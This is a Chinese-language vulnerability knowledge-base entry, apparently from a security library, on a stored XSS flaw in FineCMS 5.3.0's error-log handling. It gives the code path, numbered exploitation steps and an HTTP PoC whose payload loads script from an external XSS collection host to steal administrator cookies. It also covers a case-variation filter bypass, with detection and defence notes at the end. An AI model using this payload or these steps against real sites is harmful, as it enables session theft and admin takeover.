---
id: web-generic-xss-finecms-errorlog-stored-xss
title: FineCMS 5.3.0 错误日志未过滤写入路由参数：未命中控制器的 c/m 值嵌入 404 日志，管理员查看错误日志时触发存储型 XSS
type: scenario
domain: web
path: web/generic/xss
technique: finecms-errorlog-route-stored-xss
tags:
- php
- finecms
- cms
- xss
- stored
- log-injection
- codeigniter
cve: []
severity: medium
confidence: high
affected_versions: FineCMS v5.3.0
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V894
  verified_at: '2026-11-17T07:07:51+08:00'
  notes: '已对照原文与截图核对：img01/02 Log::write_log 的 $msg 直接拼接 fwrite；img03 Common.php log_message→write_log；img04 Exceptions.php show_404($page,$log_error) 调 log_message(''error'',$heading.'': ''.$page)；img05/06 CodeIgniter.php show_404($RTR->directory.$class.''/''.$method)；img07 payload c=x&m=ss<sCRiPt/SrC=//xss.pt/bymu>；img08 后台错误日志出现『404 Page Not Found: X/ss』（script 段被浏览器当标签解析，佐证存储 XSS）。affected_versions 按原文 v5.3.0 设置。判重：与 h3blog XFF 日志、jfinalcms 留言等存储点不同，dedup 全 new/related，dup-scan 无本卡 pair。未复现。'
url: /docs/web/generic/xss/web-generic-xss-finecms-errorlog-stored-xss/
draft: false
kb_aliases:
- FineCMS 错误日志 XSS
- FineCMS 5.3.0 存储型 XSS
- show_404 日志注入
- write_log XSS
- CI 路由 XSS
---

## 一句话结论

FineCMS 5.3.0 在记录 404 错误日志时把用户可控的路由片段（控制器 `c`/方法 `m` 拼接串）原样写进日志文件并由后台错误日志页渲染，`Log::write_log()` 里的 `fwrite($fp, ...$msg...)` 没有任何过滤；访问 `index.php?c=x&m=ss<sCRiPt/SrC=//xss平台>` 即可把恶意脚本写入错误日志，管理员在后台查看错误日志时脚本执行，窃取管理员 Cookie/会话。

## 原理

- **写入点不转义**：`system/core/Log.php` 的 `write_log($level, $msg)` 直接把 `$msg` 拼进 `$message` 后 `fwrite` 到 `cache/errorlog/log-<日期>.php`，不做 HTML 实体或标签过滤。
- **调用链可达用户输入**：`system/core/Exceptions.php` 的 `show_404($page, $log_error=TRUE)` 在记录日志时调用 `log_message('error', $heading.': '.$page)`；`system/core/Common.php` 的 `log_message()` 再转给 `Log::write_log()`。
- **路由参数进入 $page**：`system/core/CodeIgniter.php` 在路由未命中时执行 `show_404($RTR->directory.$class.'/'.$method)`；`$class`/`$method` 来自 `c`/`m` 等路由参数（应用未在 Router 中登记该控制器/方法时直接进入 404 分支），攻击者把 HTML/JS 放进这两个参数即可。
- **为什么是存储型**：日志落盘后持久存在，后台「错误日志」页面会读取并展示日志内容（或以 .php 文件形式被后台页面加载），脚本在管理员浏览器上下文执行；原文用 XSS 平台接收管理员 Cookie 并成功登录后台。
- **触发细节**：payload 中的 `<script>` 可用大小写/斜杠变体（`<sCRiPt/SrC=...>`）规避简单的脚本标签匹配；日志文件本身是 `.php`，用 JS 而非 PHP 代码可避免直接访问时被当 PHP 执行而出错。

## 触发条件

- 目标为 FineCMS 5.3.0（原文标注）。
- 前台路由参数 `c`/`m`（或等价路由段）可控且未命中路由控制器，能触发 `show_404` 并写入错误日志。
- 管理员会访问后台「错误日志」页面（或日志以可渲染形式被管理员打开）。
- 日志目录可写（默认 `cache/errorlog/`）。

## 利用步骤

1. 确认站点为 FineCMS，且 `index.php?c=<不存在>&m=<不存在>` 能正常返回 404 页面。
2. 构造带脚本的路由参数：`/index.php?c=x&m=ss<sCRiPt/SrC=//xss平台地址>`（原文使用 `m=ss<sCRiPt/SrC=//xss.pt/bymu>`）。
3. 请求后，payload 经 `show_404 → log_message → write_log` 写入 `cache/errorlog/log-YYYY-MM-DD.php`。
4. 等待管理员在后台打开「错误日志」，页面渲染该条记录时脚本执行。
5. XSS 平台收到管理员 Cookie/会话后，用其登录后台完成接管（原文演示取得后台权限）。

## PoC

```http
GET /index.php?c=x&m=ss<sCRiPt/SrC=//xss.pt/bymu> HTTP/1.1
Host: target
```

后台错误日志页对应记录（原文截图）：`2021-07-08 19:20:57  404 Page Not Found: X/ss`（日志中的路由片段即攻击者可控内容）。

## 变体与关联

- 其他 CodeIgniter 系 CMS 的 `show_404`/`log_message` 日志注入同理：凡日志写入用户可控字符串且后台有日志查看页，都可尝试存储型 XSS。
- 若日志文件可被 Web 直接访问，还可尝试在 payload 中注入 PHP 代码（需绕过 `<?php` 与文件名/.php 解析限制）。
- 关联：库内其他存储型 XSS 卡（留言/资料字段入库后后台渲染）机制相同，本卡差异在"日志作为存储载体"。

## 检测与防御

- 检测：请求路径/参数中包含 `<script`、`SrC=`、`sCRiPt` 等标签特征；错误日志文件出现 HTML 标签；后台日志页面的输出编码缺失。
- 防御：日志写入前对消息做 HTML 实体编码或剥离标签；后台日志页输出时统一 `htmlspecialchars`；限制路由参数白名单；日志目录禁止 Web 直接访问，后台日志查看加 CSRF/二次认证。
